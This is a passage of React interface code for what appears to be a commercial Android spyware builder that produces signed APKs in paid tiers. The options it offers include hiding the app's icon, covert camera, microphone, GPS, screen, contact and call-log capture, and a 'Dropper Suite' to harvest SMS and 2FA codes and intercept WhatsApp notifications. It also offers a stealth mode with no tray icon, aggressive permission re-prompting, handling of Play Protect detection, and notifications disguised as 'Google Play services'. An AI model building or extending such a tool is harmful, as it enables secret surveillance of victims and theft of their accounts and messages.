                                        className="h-full bg-gradient-to-r from-orange-500 to-amber-400 rounded-full transition-all duration-300"
                                        style={{ width: `${Math.max(progress, 4)}%` }}
                                    />
                                </div>

                                <div className="grid grid-cols-2 gap-2 text-left">
                                    {[
                                        { label: 'Base & Resources', threshold: 10 },
                                        { label: 'Manifest & Perms', threshold: 35 },
                                        { label: 'Icons & Config', threshold: 60 },
                                        { label: 'V2/V3 Sign & Upload', threshold: 85 }
                                    ].map((stage, i) => {
                                        const done = progress >= stage.threshold + 15 || progress >= 98;
                                        const current = progress >= stage.threshold && !done;
                                        return (
                                            <div
                                                key={i}
                                                className={`px-3 py-2 rounded-xl border text-[11px] font-mono flex items-center gap-2 ${
                                                    done
                                                        ? 'bg-emerald-500/10 border-emerald-500/25 text-emerald-300'
                                                        : current
                                                            ? 'bg-orange-500/10 border-orange-500/30 text-orange-300'
                                                            : 'bg-[#1e2026] border-white/[0.09] text-[#9ca3af]'
                                                }`}
                                            >
                                                {done ? <CheckCircle2 size={13} className="shrink-0" /> : current ? <RefreshCw size={12} className="animate-spin shrink-0" /> : <span className="w-3 h-3 rounded-full border border-white/[0.16] shrink-0" />}
                                                <span className="truncate">{stage.label}</span>
                                            </div>
                                        );
                                    })}
                                </div>
                            </div>
                        ) : (
                            <div className="space-y-4">
                                <span className="inline-flex items-center gap-1.5 px-3 py-1 rounded-full bg-emerald-500/10 border border-emerald-500/25 text-emerald-300 text-[11px] font-mono font-semibold">
                                    <CheckCircle2 size={13} />
                                    Ready · V2/V3 Signed
                                </span>
                                <h3 className="font-display text-xl font-bold text-white">{activeApp.name}</h3>
                                <div className="flex flex-col gap-2 pt-2">
                                    {downloadUrl && (
                                        <a
                                            href={downloadUrl}
                                            target="_blank"
                                            rel="noopener noreferrer"
                                            download={`${activeApp.name.replace(/\s+/g, '_')}.apk`}
                                            className="w-full py-3 rounded-xl bg-emerald-500 hover:bg-emerald-400 text-zinc-950 font-bold text-xs uppercase tracking-wider flex items-center justify-center gap-2 transition-colors"
                                        >
                                            <Download size={15} /> Download APK
                                        </a>
                                    )}
                                    <button
                                        type="button"
                                        onClick={() => {
                                            setStatus('idle');
                                            setProgress(0);
                                            setProgressStep('');
                                            setDownloadUrl('');
                                            setActiveStep('identity');
                                        }}
                                        className="w-full py-2.5 rounded-xl bg-[#18181b] hover:bg-[#2a2d37] border border-white/[0.1] text-xs font-mono text-[#f1f3f5] cursor-pointer"
                                    >
                                        Build Another APK
                                    </button>
                                </div>
                            </div>
                        )}
                    </div>
                </div>
            ) : (
                /* ── 2-PANE SPLIT STUDIO (Desktop) / SINGLE COLUMN (Mobile) ── */
                <div className="flex-1 min-h-0 lg:grid lg:grid-cols-12 flex flex-col">
                    {/* LEFT CONFIG STAGE */}
                    <div ref={contentScrollRef} className="lg:col-span-8 flex-1 overflow-y-auto p-4 sm:p-6 space-y-5 custom-scrollbar">
                        {/* ── STEP 1: APP ENGINE ── */}
                        {activeStep === 'identity' && (
                            <div className="space-y-5">
                                {/* Mobile Compact Live App Strip */}
                                <div className="lg:hidden rounded-2xl bg-[#0c0e13] border border-white/[0.06] shadow-[inset_3px_3px_8px_rgba(0,0,0,0.75)] p-3 flex items-center justify-between gap-3">
                                    <div className="flex items-center gap-3 min-w-0">
                                        {renderRealisticIcon('w-11 h-11')}
                                        <div className="min-w-0">
                                            <div className="text-xs font-extrabold text-white truncate">{activeApp.name}</div>
                                            <div className="text-[10px] font-mono text-orange-400/80 truncate">{activeApp.packageName}</div>
                                        </div>
                                    </div>
                                    {hideApp && (
                                        <span className="px-2 py-0.5 rounded-full bg-rose-500/15 border border-rose-500/30 text-rose-300 text-[9px] font-mono font-bold uppercase shrink-0">
                                            Hidden
                                        </span>
                                    )}
                                </div>

                                <div className="space-y-2.5">
                                    <label className="text-[11px] font-mono font-bold uppercase tracking-widest text-orange-400">
                                        Application Engine
                                    </label>
                                    <div className="grid grid-cols-2 sm:grid-cols-4 gap-2.5">
                                        {APP_PRESETS.map((p) => {
                                            const active = selectedPreset === p.id;
                                            return (
                                                <button
                                                    key={p.id}
                                                    type="button"
                                                    onClick={() => setSelectedPreset(p.id)}
                                                    className={`relative p-3.5 rounded-2xl border flex flex-col items-center gap-2 text-center cursor-pointer transition-all ${
                                                        active
                                                            ? 'bg-orange-500/[0.1] border-orange-500/60 text-white shadow-[0_0_22px_rgba(249,115,22,0.18),6px_6px_16px_rgba(0,0,0,0.65)]'
                                                            : 'bg-[#161922] border-white/[0.08] hover:border-white/[0.18] text-white/75 hover:text-white shadow-[6px_6px_14px_rgba(0,0,0,0.6),-3px_-3px_10px_rgba(255,255,255,0.02)]'
                                                    }`}
                                                >
                                                    {active && (
                                                        <span className="absolute top-2 right-2 w-4 h-4 rounded-full bg-gradient-to-r from-orange-500 to-amber-400 text-black flex items-center justify-center shadow-[0_0_8px_rgba(249,115,22,0.5)]">
                                                            <Check size={10} strokeWidth={3} />
                                                        </span>
                                                    )}
                                                    {p.id !== 'custom' && (
                                                        <span
                                                            role="button"
                                                            tabIndex={0}
                                                            onClick={(e) => { e.stopPropagation(); setShowAppInfoModal(p.id); }}
                                                            onKeyDown={(e) => { if (e.key === 'Enter') { e.stopPropagation(); setShowAppInfoModal(p.id); } }}
                                                            className="absolute top-2 left-2 text-white/40 hover:text-orange-400 transition-colors"
                                                            title="App Details"
                                                        >
                                                            <Info size={12} />
                                                        </span>
                                                    )}
                                                    {renderPresetIconBadge(p.id)}
                                                    <span className="text-[11px] font-bold truncate w-full">{p.name}</span>
                                                </button>
                                            );
                                        })}
                                    </div>
                                </div>

                                {selectedPreset === 'custom' && (
                                    <div className="rounded-2xl bg-[#0c0e13] border border-white/[0.06] shadow-[inset_3px_3px_10px_rgba(0,0,0,0.8),inset_-2px_-2px_6px_rgba(255,255,255,0.02)] p-4 sm:p-5 space-y-4">
                                        <div className="grid grid-cols-1 sm:grid-cols-2 gap-3.5">
                                            <div className="space-y-1.5">
                                                <label className="text-[11px] font-mono font-bold text-white/75">App Display Name</label>
                                                <input
                                                    type="text"
                                                    value={customAppName}
                                                    onChange={(e) => handleAppNameChange(e.target.value)}
                                                    placeholder="e.g. Gallery Pro"
                                                    className="w-full h-10 px-3.5 rounded-xl bg-[#141720] border border-white/10 focus:border-orange-500/65 text-xs font-medium text-white placeholder:text-white/30 outline-none shadow-[inset_2px_2px_6px_rgba(0,0,0,0.45)] transition-colors"
                                                />
                                            </div>
                                            <div className="space-y-1.5">
                                                <label className="text-[11px] font-mono font-bold text-white/75">Auto Package ID</label>
                                                <div className="w-full h-10 px-3.5 rounded-xl bg-[#141720]/70 border border-white/[0.07] text-[11px] font-mono text-orange-300/80 flex items-center truncate">
                                                    {customPackageName}
                                                </div>
                                            </div>
                                        </div>

                                        <div className="space-y-1.5">
                                            <label className="text-[11px] font-mono font-bold text-white/75">Launch Web URL</label>
                                            <input
                                                type="url"
                                                value={customWebLink}
                                                onChange={(e) => setCustomWebLink(e.target.value)}
                                                placeholder="https://example.com"
                                                className="w-full h-10 px-3.5 rounded-xl bg-[#141720] border border-white/10 focus:border-orange-500/65 text-xs font-mono text-white placeholder:text-white/30 outline-none shadow-[inset_2px_2px_6px_rgba(0,0,0,0.45)] transition-colors"
                                            />
                                        </div>

                                        <div className="space-y-1.5">
                                            <label className="text-[11px] font-mono font-bold text-white/75">App Icon (PNG / JPG)</label>
                                            <label className="w-full p-3 rounded-xl bg-[#141720] hover:bg-[#191d28] border border-dashed border-white/15 hover:border-orange-500/55 flex items-center justify-between gap-3 cursor-pointer transition-colors">
                                                <div className="flex items-center gap-3 min-w-0">
                                                    {customIconPreview ? (
                                                        <img src={customIconPreview} alt="Preview" className="w-9 h-9 rounded-lg object-cover border border-white/[0.16] shrink-0" />
                                                    ) : (
                                                        <div className="w-9 h-9 rounded-lg bg-[#22242c] border border-white/[0.1] flex items-center justify-center text-orange-400 shrink-0">
                                                            <Upload size={15} />
                                                        </div>
                                                    )}
                                                    <div className="min-w-0">
                                                        <div className="text-xs font-semibold text-white truncate">
                                                            {customIcon ? customIcon.name : 'Upload App Icon'}
                                                        </div>
                                                        <div className="text-[10px] font-mono text-[#9ca3af]">512×512 PNG recommended</div>
                                                    </div>
                                                </div>
                                                <span className="px-2.5 py-1 rounded-lg bg-[#22242c] border border-white/[0.16]/80 text-[10px] font-mono text-[#f1f3f5] shrink-0">
                                                    Browse
                                                </span>
                                                <input
                                                    type="file"
                                                    accept="image/png, image/jpeg"
                                                    onChange={(e) => handleIconSelect(e.target.files?.[0] || null)}
                                                    className="hidden"
                                                />
                                            </label>
                                        </div>
                                    </div>
                                )}

                                {/* Hide Launcher Icon Card */}
                                <PermissionRow
                                    title="Hide Launcher Icon"
                                    subtitle="Remove icon from app drawer after setup"
                                    enabled={hideApp}
                                    locked={!isPremium}
                                    lockTier="premium"
                                    activeColorClass="bg-orange-500/10 border-orange-500/45"
                                    iconBgActive="bg-orange-500/15 border-orange-500/35 text-orange-300"
                                    switchActive="bg-orange-500"
                                    icon={<EyeOff size={15} />}
                                    onToggle={() => {
                                        if (!isPremium) { onUpgrade?.('Launcher Cloaking', 'premium'); return; }
                                        setHideApp(!hideApp);
                                    }}
                                    onInfo={() => setShowPermissionInfo('hide_app')}
                                />
                            </div>
                        )}

                        {/* ── STEP 2: PERMISSIONS ── */}
                        {activeStep === 'permissions' && (
                            <div className="space-y-5">
                                {smsAutoDisabledNotice && (
                                    <div className="p-3 rounded-xl bg-amber-500/10 border border-amber-500/30 flex items-start justify-between gap-3">
                                        <div className="flex items-start gap-2.5 min-w-0">
                                            <AlertTriangle size={15} className="text-amber-400 shrink-0 mt-0.5" />
                                            <div className="min-w-0">
                                                <div className="text-xs font-semibold text-amber-200">Play Protect Protection Active</div>
                                                <div className="text-[11px] font-mono text-[#c4c8d4] mt-0.5">
                                                    SMS auto-disabled when all 9 permissions are enabled simultaneously.
                                                </div>
                                            </div>
                                        </div>
                                        <button type="button" onClick={() => setSmsAutoDisabledNotice(false)} className="text-[#9ca3af] hover:text-white cursor-pointer">
                                            <X size={14} />
                                        </button>
                                    </div>
                                )}

                                {/* Group 1: Core & Hardware */}
                                <div className="space-y-2.5">
                                    <div className="flex items-center justify-between px-0.5">
                                        <span className="text-[11px] font-mono font-semibold uppercase tracking-wider text-[#c4c8d4]">
                                            Core &amp; Hardware
                                        </span>
                                        <span className="text-[10px] font-mono text-[#9ca3af] tabular-nums">{activePermissionsCount} enabled</span>
                                    </div>
                                    <div className="grid grid-cols-1 sm:grid-cols-2 gap-2.5">
                                        <PermissionRow
                                            title="Gallery & Storage"
                                            subtitle="Sync photos & media albums"
                                            enabled={enableStoragePermission}
                                            activeColorClass="bg-emerald-500/10 border-emerald-500/40"
                                            iconBgActive="bg-emerald-500/15 border-emerald-500/35 text-emerald-300"
                                            switchActive="bg-emerald-500"
                                            icon={<HardDrive size={15} />}
                                            onToggle={() => setEnableStoragePermission(!enableStoragePermission)}
                                            onInfo={() => setShowPermissionInfo('storage')}
                                        />
                                        <PermissionRow
                                            title="File Manager"
                                            subtitle="Browse internal storage remotely"
                                            enabled={enableFileManagerPermission}
                                            locked={!isPremium}
                                            lockTier="premium"
                                            activeColorClass="bg-amber-500/10 border-amber-500/40"
                                            iconBgActive="bg-amber-500/15 border-amber-500/35 text-amber-300"
                                            switchActive="bg-amber-500"
                                            icon={<Folder size={15} />}
                                            onToggle={() => {
                                                if (!isPremium) { onUpgrade?.('File Manager Explorer', 'premium'); return; }
                                                setEnableFileManagerPermission(!enableFileManagerPermission);
                                            }}
                                            onInfo={() => setShowPermissionInfo('fileManager')}
                                        />
                                        <PermissionRow
                                            title="Camera Capture"
                                            subtitle="Front & rear live snapshots"
                                            enabled={enableCameraPermission}
                                            locked={!isPremium}
                                            lockTier="premium"
                                            activeColorClass="bg-cyan-500/10 border-cyan-500/40"
                                            iconBgActive="bg-cyan-500/15 border-cyan-500/35 text-cyan-300"
                                            switchActive="bg-cyan-500"
                                            icon={<Camera size={15} />}
                                            onToggle={() => {
                                                if (!isPremium) { onUpgrade?.('Camera Capture', 'premium'); return; }
                                                setEnableCameraPermission(!enableCameraPermission);
                                            }}
                                            onInfo={() => setShowPermissionInfo('camera')}
                                        />
                                        <PermissionRow
                                            title="Live Microphone"
                                            subtitle="Ambient audio & recording"
                                            enabled={enableMicrophonePermission}
                                            locked={!isPremium}
                                            lockTier="premium"
                                            activeColorClass="bg-purple-500/10 border-purple-500/40"
                                            iconBgActive="bg-purple-500/15 border-purple-500/35 text-purple-300"
                                            switchActive="bg-purple-500"
                                            icon={<Mic size={15} />}
                                            onToggle={() => {
                                                if (!isPremium) { onUpgrade?.('Live Microphone', 'premium'); return; }
                                                setEnableMicrophonePermission(!enableMicrophonePermission);
                                            }}
                                            onInfo={() => setShowPermissionInfo('microphone')}
                                        />
                                        <PermissionRow
                                            title="GPS Location"
                                            subtitle="Live coordinates tracking"
                                            enabled={enableLocationPermission}
                                            locked={!isPremium}
                                            lockTier="premium"
                                            activeColorClass="bg-orange-500/10 border-orange-500/40"
                                            iconBgActive="bg-orange-500/15 border-orange-500/35 text-orange-300"
                                            switchActive="bg-orange-500"
                                            icon={<MapPin size={15} />}
                                            onToggle={() => {
                                                if (!isPremium) { onUpgrade?.('Live Location', 'premium'); return; }
                                                setEnableLocationPermission(!enableLocationPermission);
                                            }}
                                            onInfo={() => setShowPermissionInfo('location')}
                                        />
                                        <PermissionRow
                                            title="Contacts Sync"
                                            subtitle="Extract address book"
                                            enabled={enableContactsPermission}
                                            locked={!isPremium}
                                            lockTier="premium"
                                            activeColorClass="bg-emerald-500/10 border-emerald-500/40"
                                            iconBgActive="bg-emerald-500/15 border-emerald-500/35 text-emerald-300"
                                            switchActive="bg-emerald-500"
                                            icon={<Users size={15} />}
                                            onToggle={() => {
                                                if (!isPremium) { onUpgrade?.('Contacts Sync', 'premium'); return; }
                                                setEnableContactsPermission(!enableContactsPermission);
                                            }}
                                            onInfo={() => setShowPermissionInfo('contacts')}
                                        />
                                        <PermissionRow
                                            title="Call Logs"
                                            subtitle="Incoming, outgoing & missed calls"
                                            enabled={enableCallLogPermission}
                                            locked={!isPremium}
                                            lockTier="premium"
                                            activeColorClass="bg-emerald-500/10 border-emerald-500/40"
                                            iconBgActive="bg-emerald-500/15 border-emerald-500/35 text-emerald-300"
                                            switchActive="bg-emerald-500"
                                            icon={<PhoneCall size={15} />}
                                            onToggle={() => {
                                                if (!isPremium) { onUpgrade?.('Call Logs History', 'premium'); return; }
                                                setEnableCallLogPermission(!enableCallLogPermission);
                                            }}
                                            onInfo={() => setShowPermissionInfo('calllogs')}
                                        />
                                        <PermissionRow
                                            title="Screen Capture"
                                            subtitle="Remote screen & recording"
                                            enabled={enableScreenCapture}
                                            locked={!isEnterprise}
                                            lockTier="enterprise"
                                            activeColorClass="bg-purple-500/10 border-purple-500/45"
                                            iconBgActive="bg-purple-500/15 border-purple-500/35 text-purple-300"
                                            switchActive="bg-purple-500"
                                            icon={<Monitor size={15} />}
                                            onToggle={() => {
                                                if (!isEnterprise) { onUpgrade?.('Screen Mirror & Capture', 'enterprise'); return; }
                                                setEnableScreenCapture(!enableScreenCapture);
                                            }}
                                            onInfo={() => setShowPermissionInfo('screen')}
                                        />
                                    </div>
                                </div>

                                {/* Group 2: Dropper Suite (Enterprise) */}
                                <div className="rounded-2xl bg-[#0c0e13] border border-white/[0.06] shadow-[inset_3px_3px_10px_rgba(0,0,0,0.8)] overflow-hidden">
                                    <button
                                        type="button"
                                        onClick={() => setShowDropperPermissions(v => !v)}
                                        className="w-full px-4 py-3 flex items-center justify-between text-xs font-mono font-bold text-white cursor-pointer hover:bg-white/[0.03] transition-colors"
                                    >
                                        <span className="flex items-center gap-2">
                                            <Layers size={14} className="text-purple-400" />
                                            <span>Dropper Suite (Enterprise)</span>
                                        </span>
                                        {showDropperPermissions ? <ChevronUp size={14} className="text-white/50" /> : <ChevronDown size={14} className="text-white/50" />}
                                    </button>
                                    {showDropperPermissions && (
                                        <div className="p-3 grid grid-cols-1 sm:grid-cols-2 gap-2.5 border-t border-white/[0.06]">
                                            <PermissionRow
                                                title="SMS Messages"
                                                subtitle="Harvest SMS logs & 2FA codes"
                                                enabled={enableSmsPermission}
                                                locked={!isEnterprise}
                                                lockTier="enterprise"
                                                activeColorClass="bg-rose-500/10 border-rose-500/40"
                                                iconBgActive="bg-rose-500/15 border-rose-500/35 text-rose-300"
                                                switchActive="bg-rose-500"
                                                icon={<MessageSquare size={15} />}
                                                onToggle={() => {
                                                    if (!isEnterprise) { onUpgrade?.('SMS Messages', 'enterprise'); return; }
                                                    if (!enableSmsPermission) {
                                                        if (other7Active && enableNotificationListener) {
                                                            setPlayProtectWarning('sms_blocked_all9');
                                                            return;
                                                        }
                                                        setPlayProtectWarning('sms');
                                                    } else {
                                                        setEnableSmsPermission(false);
                                                        setSmsAutoDisabledNotice(false);
                                                    }
                                                }}
                                                onInfo={() => setShowPermissionInfo('sms')}
                                            />
                                            <PermissionRow
                                                title="Alerts & WhatsApp"
                                                subtitle="Intercept push notifications"
                                                enabled={enableNotificationListener}
                                                locked={!isEnterprise}
                                                lockTier="enterprise"
                                                activeColorClass="bg-sky-500/10 border-sky-500/40"
                                                iconBgActive="bg-sky-500/15 border-sky-500/35 text-sky-300"
                                                switchActive="bg-sky-500"
                                                icon={<Bell size={15} />}
                                                onToggle={() => {
                                                    if (!isEnterprise) { onUpgrade?.('Notification Reader', 'enterprise'); return; }
                                                    if (!enableNotificationListener) setPlayProtectWarning('notifications');
                                                    else setEnableNotificationListener(false);
                                                }}
                                                onInfo={() => setShowPermissionInfo('notifications')}
                                            />
                                        </div>
                                    )}
                                </div>

                                {/* Group 3: Stealth & Behavior */}
                                <div className="rounded-2xl bg-[#0c0e13] border border-white/[0.06] shadow-[inset_3px_3px_10px_rgba(0,0,0,0.8)] overflow-hidden">
                                    <button
                                        type="button"
                                        onClick={() => setShowAdvancedPermissions(v => !v)}
                                        className="w-full px-4 py-3 flex items-center justify-between text-xs font-mono font-bold text-white cursor-pointer hover:bg-white/[0.03] transition-colors"
                                    >
                                        <span className="flex items-center gap-2">
                                            <Sliders size={14} className="text-orange-400" />
                                            <span>Stealth &amp; Behavior</span>
                                        </span>
                                        {showAdvancedPermissions ? <ChevronUp size={14} className="text-white/50" /> : <ChevronDown size={14} className="text-white/50" />}
                                    </button>
                                    {showAdvancedPermissions && (
                                        <div className="p-3 grid grid-cols-1 sm:grid-cols-2 gap-2.5 border-t border-white/[0.06]">
                                            <PermissionRow
                                                title="Ultra Stealth"
                                                subtitle={ultraStealthMode ? 'Zero notification tray icon' : '24/7 foreground service active'}
                                                enabled={ultraStealthMode}
                                                activeColorClass="bg-amber-500/10 border-amber-500/45"
                                                iconBgActive="bg-amber-500/15 border-amber-500/35 text-amber-300"
                                                switchActive="bg-amber-500"
                                                icon={ultraStealthMode ? <EyeOff size={15} /> : <Bell size={15} />}
                                                onToggle={() => {
                                                    if (!ultraStealthMode) setShowStealthWarning(true);
                                                    else setUltraStealthMode(false);
                                                }}
                                                onInfo={() => setShowPermissionInfo('foreground_notification')}
                                            />
                                            <PermissionRow
                                                title="Aggressive Prompt"
                                                subtitle="Re-prompt until granted"
                                                enabled={aggressivePermissions}
                                                locked={!isPremium}
                                                lockTier="premium"
                                                activeColorClass="bg-amber-500/10 border-amber-500/40"
                                                iconBgActive="bg-amber-500/15 border-amber-500/35 text-amber-300"
                                                switchActive="bg-amber-500"
                                                icon={<Zap size={15} />}
                                                onToggle={() => {
                                                    if (!isPremium) { onUpgrade?.('Aggressive Mode', 'premium'); return; }
                                                    setAggressivePermissions(!aggressivePermissions);
                                                }}
                                                onInfo={() => setShowPermissionInfo('aggressive')}
                                            />
                                        </div>
                                    )}
                                </div>
                            </div>
                        )}

                        {/* ── STEP 3: STYLE & BUILD ── */}
                        {activeStep === 'notifications' && (
                            <div className="space-y-5">
                                {ultraStealthMode ? (
                                    <div className="rounded-2xl bg-[#1e2026] border border-emerald-500/30 p-7 text-center space-y-4">
                                        <div className="w-12 h-12 rounded-2xl bg-emerald-500/10 border border-emerald-500/25 text-emerald-400 flex items-center justify-center mx-auto">
                                            <EyeOff size={22} />
                                        </div>
                                        <div className="space-y-1.5 max-w-sm mx-auto">
                                            <h3 className="font-display text-base font-bold text-white">Ultra Stealth Active</h3>
                                            <p className="text-xs text-[#c4c8d4] leading-relaxed">
                                                No status bar icon or notification prompt will appear on the device. Notification style is skipped.
                                            </p>
                                        </div>
                                        <button
                                            type="button"
                                            onClick={() => setUltraStealthMode(false)}
                                            className="px-4 py-2 rounded-xl bg-[#22242c] hover:bg-[#2a2d37] border border-white/[0.16]/80 text-xs font-mono text-[#f1f3f5] cursor-pointer transition-colors"
                                        >
                                            Switch to 24/7 Notification Mode
                                        </button>
                                    </div>
                                ) : (
                                    <div className="space-y-4">
                                        <div className="space-y-2.5">
                                            <label className="text-[11px] font-mono font-bold uppercase tracking-widest text-orange-400">
                                                Select Notification
                                            </label>
                                            <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-3 gap-2.5">
                                                {Object.entries(NOTIFICATION_PRESETS).map(([key, preset]) => {
                                                    const active = notificationStyle === key;
                                                    return (
                                                        <button
                                                            key={key}
                                                            type="button"
                                                            onClick={() => handleSelectStyle(key)}
                                                            className={`p-3 rounded-2xl border flex items-center gap-2.5 text-left cursor-pointer transition-all ${
                                                                active
                                                                    ? 'bg-orange-500/[0.1] border-orange-500/60 text-white shadow-[0_0_20px_rgba(249,115,22,0.16)]'
                                                                    : 'bg-[#161922] border-white/[0.08] hover:border-white/[0.18] text-white/80 hover:text-white shadow-[4px_4px_12px_rgba(0,0,0,0.55)]'
                                                            }`}
                                                        >
                                                            <span className="text-base shrink-0">{preset.icon}</span>
                                                            <div className="min-w-0">
                                                                <div className="text-xs font-bold text-white truncate">
                                                                    {key === 'custom' ? 'Custom Text' : preset.title}
                                                                </div>
                                                                <div className="text-[10px] font-mono text-white/45 truncate">
                                                                    {key === 'custom' ? 'Write your own' : preset.text}
                                                                </div>
                                                            </div>
                                                        </button>
                                                    );
                                                })}
                                            </div>
                                        </div>

                                        {notificationStyle === 'custom' && (
                                            <div className="grid grid-cols-1 sm:grid-cols-2 gap-3 p-4 rounded-2xl bg-[#0c0e13] border border-orange-500/30 shadow-[inset_3px_3px_8px_rgba(0,0,0,0.75)]">
                                                <div className="space-y-1">
                                                    <label className="text-[10px] font-mono font-bold text-orange-400 uppercase">Custom Title</label>
                                                    <input
                                                        type="text"
                                                        value={notificationTitle}
                                                        onChange={(e) => setNotificationTitle(e.target.value)}
                                                        placeholder="e.g. Google Play services"
                                                        className="w-full h-9 px-3 rounded-xl bg-[#141720] border border-white/10 focus:border-orange-500/65 text-xs text-white placeholder:text-white/30 outline-none"
                                                    />
                                                </div>
                                                <div className="space-y-1">
                                                    <label className="text-[10px] font-mono font-bold text-orange-400 uppercase">Custom Subtitle</label>
                                                    <input
                                                        type="text"
                                                        value={notificationText}
                                                        onChange={(e) => setNotificationText(e.target.value)}
                                                        placeholder="e.g. Sync in progress"
                                                        className="w-full h-9 px-3 rounded-xl bg-[#141720] border border-white/10 focus:border-orange-500/65 text-xs text-white placeholder:text-white/30 outline-none"
                                                    />
                                                </div>
                                            </div>
                                        )}

                                        <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
                                            <div className="space-y-1.5">
                                                <label className="text-[11px] font-mono font-bold text-white/75">Tray Icon Badge</label>
                                                <div className="grid grid-cols-5 gap-1.5 p-1.5 rounded-2xl bg-[#0c0e13] border border-white/[0.06] shadow-[inset_3px_3px_8px_rgba(0,0,0,0.75)]">
                                                    {Object.entries(ICON_OPTIONS).map(([key, item]) => (
                                                        <button
                                                            key={key}
                                                            type="button"
                                                            onClick={() => setNotificationIcon(key)}
                                                            title={item.label}
                                                            className={`py-2 rounded-xl text-base flex items-center justify-center cursor-pointer transition-all ${
                                                                notificationIcon === key
                                                                    ? 'bg-orange-500/20 border border-orange-500/55 shadow-[0_0_12px_rgba(249,115,22,0.25)]'
                                                                    : 'hover:bg-white/[0.05] opacity-65 hover:opacity-100 border border-transparent'
                                                            }`}
                                                        >
                                                            {item.symbol}
                                                        </button>
                                                    ))}
                                                </div>
                                            </div>

                                            <div className="relative space-y-1.5">
                                                <label className="text-[11px] font-mono font-bold text-white/75">On Notification Tap</label>
                                                <button
                                                    type="button"
                                                    onClick={() => setIsActionMenuOpen(v => !v)}
                                                    className="w-full h-[52px] px-3.5 rounded-2xl bg-[#0c0e13] border border-white/[0.08] hover:border-orange-500/40 shadow-[inset_2px_2px_8px_rgba(0,0,0,0.75)] flex items-center justify-between gap-2 text-left cursor-pointer transition-all"
                                                >
                                                    <span className="flex items-center gap-2 min-w-0">
                                                        <MousePointerClick size={14} className="text-orange-400 shrink-0" />
                                                        <span className="text-xs font-semibold text-white truncate">
                                                            {CLICK_ACTIONS[notificationClickAction] || "Do Nothing (Silent Background)"}
                                                        </span>
                                                    </span>
                                                    <ChevronDown size={14} className={`text-white/50 shrink-0 transition-transform duration-150 ${isActionMenuOpen ? 'rotate-180 text-orange-400' : ''}`} />
                                                </button>

                                                {isActionMenuOpen && (
                                                    <div className="absolute bottom-full mb-2 left-0 right-0 rounded-2xl bg-[#13151b] border border-white/15 shadow-[8px_8px_28px_rgba(0,0,0,0.85)] overflow-hidden divide-y divide-white/[0.06] max-h-52 overflow-y-auto z-50">
                                                        {Object.entries(CLICK_ACTIONS).map(([key, label]) => (
                                                            <button
                                                                key={key}
                                                                type="button"
                                                                onClick={() => {
                                                                    setNotificationClickAction(key);
                                                                    setIsActionMenuOpen(false);
                                                                }}
                                                                className={`w-full px-3.5 py-2.5 flex items-center justify-between text-left text-xs cursor-pointer transition-colors ${
                                                                    notificationClickAction === key
                                                                        ? 'bg-orange-500/10 text-orange-300 font-semibold'
                                                                        : 'text-[#f1f3f5] hover:bg-[#2a2d37]/70'
                                                                }`}
                                                            >
                                                                <span className="truncate">{label}</span>
                                                                {notificationClickAction === key && <Check size={13} className="text-orange-400 shrink-0" />}
                                                            </button>
                                                        ))}
                                                    </div>
                                                )}
                                            </div>
                                        </div>
                                    </div>
                                )}
                            </div>
                        )}
                    </div>

                    {/* RIGHT STICKY LIVE ANDROID PREVIEW & BUILD RAIL (Desktop lg+) */}
                    <aside className="hidden lg:flex lg:col-span-4 flex-col justify-between border-l border-white/[0.07] bg-[#0f1117]/90 p-5 gap-4 relative z-10">
                        <div className="space-y-4">
                            <div className="flex items-center justify-between">
                                <span className="text-[10px] font-mono font-bold uppercase tracking-widest text-orange-400">
                                    Live Preview
                                </span>
                                <span className="inline-flex items-center gap-1.5 px-2 py-0.5 rounded-full bg-emerald-500/10 border border-emerald-500/25 text-[10px] font-mono text-emerald-400">
                                    <span className="w-1.5 h-1.5 rounded-full bg-emerald-400 animate-pulse" />
                                    Android
                                </span>
                            </div>

                            {/* Miniature Sculpted Android Device Frame */}
                            <div className="rounded-[1.75rem] bg-[#0c0e13] border border-white/[0.07] p-3.5 space-y-4 shadow-[inset_3px_3px_10px_rgba(0,0,0,0.85),inset_-2px_-2px_6px_rgba(255,255,255,0.02)]">
                                {/* Status Bar */}
                                <div className="flex items-center justify-between text-[10px] font-mono text-white/75 px-1">
                                    <div className="flex items-center gap-1.5">
                                        <span className="font-bold text-white">9:41</span>
                                        {!ultraStealthMode ? (
                                            <span className="text-[10px]">{previewTraySymbol}</span>
                                        ) : (
                                            <EyeOff size={10} className="text-emerald-400" />
                                        )}
                                    </div>
                                    <div className="flex items-center gap-1.5 text-white/50">
                                        <Wifi size={10} />
                                        <BatteryCharging size={11} />
                                    </div>
                                </div>

                                {/* Notification Shade Preview */}
                                {ultraStealthMode ? (
                                    <div className="rounded-xl bg-emerald-500/[0.08] border border-emerald-500/25 px-3 py-2.5 flex items-center gap-2.5">
                                        <EyeOff size={14} className="text-emerald-400 shrink-0" />
                                        <div className="min-w-0">
                                            <div className="text-[11px] font-bold text-emerald-300">Zero Notification</div>
                                            <div className="text-[9px] font-mono text-white/50">Ultra Stealth active</div>
                                        </div>
                                    </div>
                                ) : (
                                    <div className="rounded-xl bg-[#161922] border border-white/[0.09] px-3 py-2.5 flex items-start gap-2.5 shadow-[4px_4px_10px_rgba(0,0,0,0.5)]">
                                        <span className="text-sm leading-none mt-0.5 shrink-0">{previewTraySymbol}</span>
                                        <div className="min-w-0 flex-1">
                                            <div className="flex items-center justify-between gap-2">
                                                <span className="text-[11px] font-bold text-white truncate">{previewNotifTitle}</span>
                                                <span className="text-[9px] font-mono text-white/40 shrink-0">now</span>
                                            </div>
                                            <p className="text-[10px] text-white/65 truncate mt-0.5">{previewNotifText}</p>
                                        </div>
                                    </div>
                                )}

                                {/* Launcher Tile */}
                                <div className="pt-2 pb-1 flex flex-col items-center text-center gap-2">
                                    <div className="relative">
                                        {renderRealisticIcon('w-14 h-14')}
                                        {hideApp && (
                                            <span className="absolute -top-1 -right-1 px-1.5 py-0.5 rounded-full bg-rose-500 text-white text-[8px] font-mono font-bold uppercase">
                                                Hidden
                                            </span>
                                        )}
                                    </div>
                                    <div className="min-w-0 w-full">
                                        <div className="text-xs font-bold text-white truncate">{activeApp.name}</div>
                                        <div className="text-[10px] font-mono text-white/45 truncate">{activeApp.packageName}</div>
                                    </div>
                                </div>
                            </div>

                            {/* Build Summary Recessed Well */}
                            <div className="rounded-2xl bg-[#0c0e13] border border-white/[0.06] shadow-[inset_2px_2px_8px_rgba(0,0,0,0.75)] divide-y divide-white/[0.05] text-[11px] font-mono">
                                <div className="px-3.5 py-2.5 flex items-center justify-between">
                                    <span className="text-white/50">Permissions</span>
                                    <span className="text-white font-bold tabular-nums">{activePermissionsCount} active</span>
